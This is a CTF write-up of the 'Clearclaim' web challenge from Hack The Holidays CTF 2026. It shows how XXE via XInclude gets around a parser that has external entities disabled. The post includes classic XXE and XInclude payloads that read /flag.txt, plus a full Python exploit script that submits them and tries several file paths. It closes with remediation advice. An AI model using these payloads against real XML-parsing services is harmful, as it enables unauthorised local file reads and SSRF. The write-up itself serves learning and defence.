---
title: "Hack The Holidays CTF 2026: Clearclaim (Web, XXE via XInclude)"
description: "Classic XXE is blocked, but XInclude was forgotten."
date: 2026-12-28 21:30:00 +0000
categories: [Writeups, Hack The Holidays CTF 2026]
hidden: true
tags: [ctf, hacktheholidays, web, xxe, xinclude]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | [Hack The Holidays CTF 2026](https://peshawarpentesters.org/) |
| **Category** | Web / XML External Entity (XXE) |
| **Difficulty** | Hard (350 pts) |
| **Platform** | WebVerse Labs |
| **Flag** | `WEBVERSE{69ab10efc52c3b1046f077c50a565c8c}` |
| **Solved By** | **0xR3v3ng3r** |

---

### XXE via XInclude, bypassing "external entities disabled"

**Overview.** Clearclaim is a claims clearinghouse for dental practices: you upload a claim file, the server validates it and routes it. One word jumps out: the claim file is XML. As soon as a server parses user-supplied XML, the first reflex is XXE (XML External Entity).

**Reconnaissance.** We sign in to the demo practice and find the upload. Validation goes through:

```
POST /api/claims/validate     (multipart, field "claim" = the XML file)
```

The server parses the XML and returns a validation report that reflects some claim fields (provider, subscriber, remarks). That reflection matters: if we can get a file's content injected into a displayed field, we can exfiltrate it directly in the response.

**First attempt: classic XXE (and why it fails).** The classic manual XXE payload declares an external entity and uses it in a field:

```xml
<?xml version="1.0"?>
<!DOCTYPE claim [ <!ENTITY xxe SYSTEM "file:///flag.txt"> ]>
<claim> ... <remarks>&xxe;</remarks> ... </claim>
```

Here it does not work: the parser has external entities disabled (a partial good practice against XXE). The `&xxe;` entity is not resolved. Many would stop here and conclude "no XXE".

![Classic XXE blocked](/assets/img/posts/hack-the-holidays-2026/clearclaim/fig1_blocked.png){: .shadow .rounded-10 }

**The vulnerability: XInclude is still active.** Disabling external entities is not enough, because an XML parser offers another resource-inclusion feature: XInclude. It is a distinct mechanism (namespace `http://www.w3.org/2001/XInclude`) that includes a file without an entity or a `DOCTYPE`. If the parser has XInclude enabled (often the default in some configs, e.g. libxml2 / Java), we can read a local file:

```xml
<claim xmlns:xi="http://www.w3.org/2001/XInclude">
  ...
  <remarks>
    <xi:include href="file:///flag.txt" parse="text"/>
  </remarks>
</claim>
```

`parse="text"` includes the file as raw text (not XML to parse), which is required for a non-XML file, and the content of `/flag.txt` is inserted into `<remarks>`, which is reflected in the validation report. This is an XXE variant (CWE-611) that bypasses the "external entities disabled" countermeasure.

**Flag capture.** We submit the claim with the `xi:include` pointing to `file:///flag.txt`. The validation report returns the file content in the `remarks` field:

![Flag exfiltrated via XInclude](/assets/img/posts/hack-the-holidays-2026/clearclaim/fig2_flag.png){: .shadow .rounded-10 }

**Flag:** `WEBVERSE{69ab10efc52c3b1046f077c50a565c8c}`

### Final exploit (A to Z)

`exploit.py` builds a valid claim containing an `xi:include` toward `file:///flag.txt` (and tries a few paths), sends it to `/api/claims/validate`, and extracts the flag from the report.

```bash
python exploit.py https://<instance>.mystery-challenges.webverselabs-pro.com
```

{% raw %}
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Exploit A-Z - Challenge "Clearclaim" (Hack The Holiday's 2026, HARD, 350 pts)
-----------------------------------------------------------------------------
Le portail valide des fichiers de reclamation au format XML. Le parseur a les
ENTITES externes desactivees (les payloads XXE classiques <!ENTITY ... SYSTEM>
sont bloques), MAIS il laisse actif le traitement **XInclude**. On lit donc le
flag via <xi:include href="file:///flag.txt" parse="text"/> : le contenu du
fichier est inline dans le document et renvoye dans le rapport de validation.

Usage : python exploit.py https://<instance>.mystery-challenges...
"""
import sys, re, requests

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://localhost"
S = requests.Session()

def validate(xml):
    r = S.post(BASE + "/api/claims/validate",
               files={"claim": ("claim.xml", xml.encode(), "text/xml")}, timeout=20)
    return r.status_code, r.text

# XInclude : fonctionne meme quand les entites externes (DOCTYPE/ENTITY) sont
# desactivees, car c'est une fonctionnalite distincte du parseur.
def xinclude(path):
    return (
        '<?xml version="1.0"?>\n'
        '<claim xmlns:xi="http://www.w3.org/2001/XInclude">\n'
        '  <provider>Maple Street Dental</provider>\n'
        '  <subscriber><name>Carla Dominguez</name><memberId>MEM-1001</memberId></subscriber>\n'
        '  <payer>Northwind Dental</payer>\n'
        '  <services><service><code>D0120</code><fee>65.00</fee></service></services>\n'
        '  <remarks><xi:include href="file://' + path + '" parse="text"/></remarks>\n'
        '</claim>'
    )

def main():
    # (facultatif) connexion a la demo practice si requise par le portail
    S.get(BASE + "/portal", timeout=20)

    for path in ["/flag.txt", "/app/flag.txt", "/flag", "/etc/hostname"]:
        code, body = validate(xinclude(path))
        flag = re.search(r"WEBVERSE\{[^}]+\}", body)
        print(f"[*] file://{path:<16} -> {code}  {'FLAG!' if flag else body[:90].strip()[:90]}")
        if flag:
            print("\n[+] FLAG :", flag.group(0)); return
    print("[-] flag non trouve a ces chemins (ajuster).")

if __name__ == "__main__":
    main()
```
{% endraw %}

### Analysis

**The attack path, end to end.** The portal accepts an XML claim file and reflects some of its fields in the validation report. The parser blocks external entities, which neutralizes the classic XXE payload, but it leaves XInclude active. So we build a claim that includes, via `<xi:include href="file:///flag.txt" parse="text"/>`, the flag file content into a reflected field (`remarks`). The server reads the file, inserts it into the document, then returns that field in the report: the flag appears directly in the response.

**The logic behind the challenge.** The vulnerability is XML injection / XXE (CWE-611), but the challenge is pedagogical because it shows that an incomplete countermeasure gives a false sense of security. Many developers "fix" XXE by disabling only external entities (`DOCTYPE`/`ENTITY`), forgetting that the same parser exposes other attack surfaces, here XInclude, which allow exactly the same thing (local file read, even SSRF via `href="http://..."`). The reflex "I blocked entities, so I am protected against XXE" is therefore false. The flaw is made worse by the server reflecting the parsed content, turning a file read into direct in-band exfiltration.

**How to fix it.** Harden the XML parser completely, not partially: disable DTD loading, general and parameter entities, and XInclude processing (`setXIncludeAware(false)`), and more broadly disable resolution of any external resource (`ACCESS_EXTERNAL_DTD` / `ACCESS_EXTERNAL_SCHEMA` set to empty string in Java, `resolve_entities=False` / `no_network=True` with lxml, etc.). The best approach is a parser configured for secure processing by default, and validating the document against a strict schema that only allows the expected business elements. Finally, never reflect parsed content from a user document as-is, which closes the in-band exfiltration channel even if an inclusion slipped through.

---

*Challenge solved by **0xR3v3ng3r***
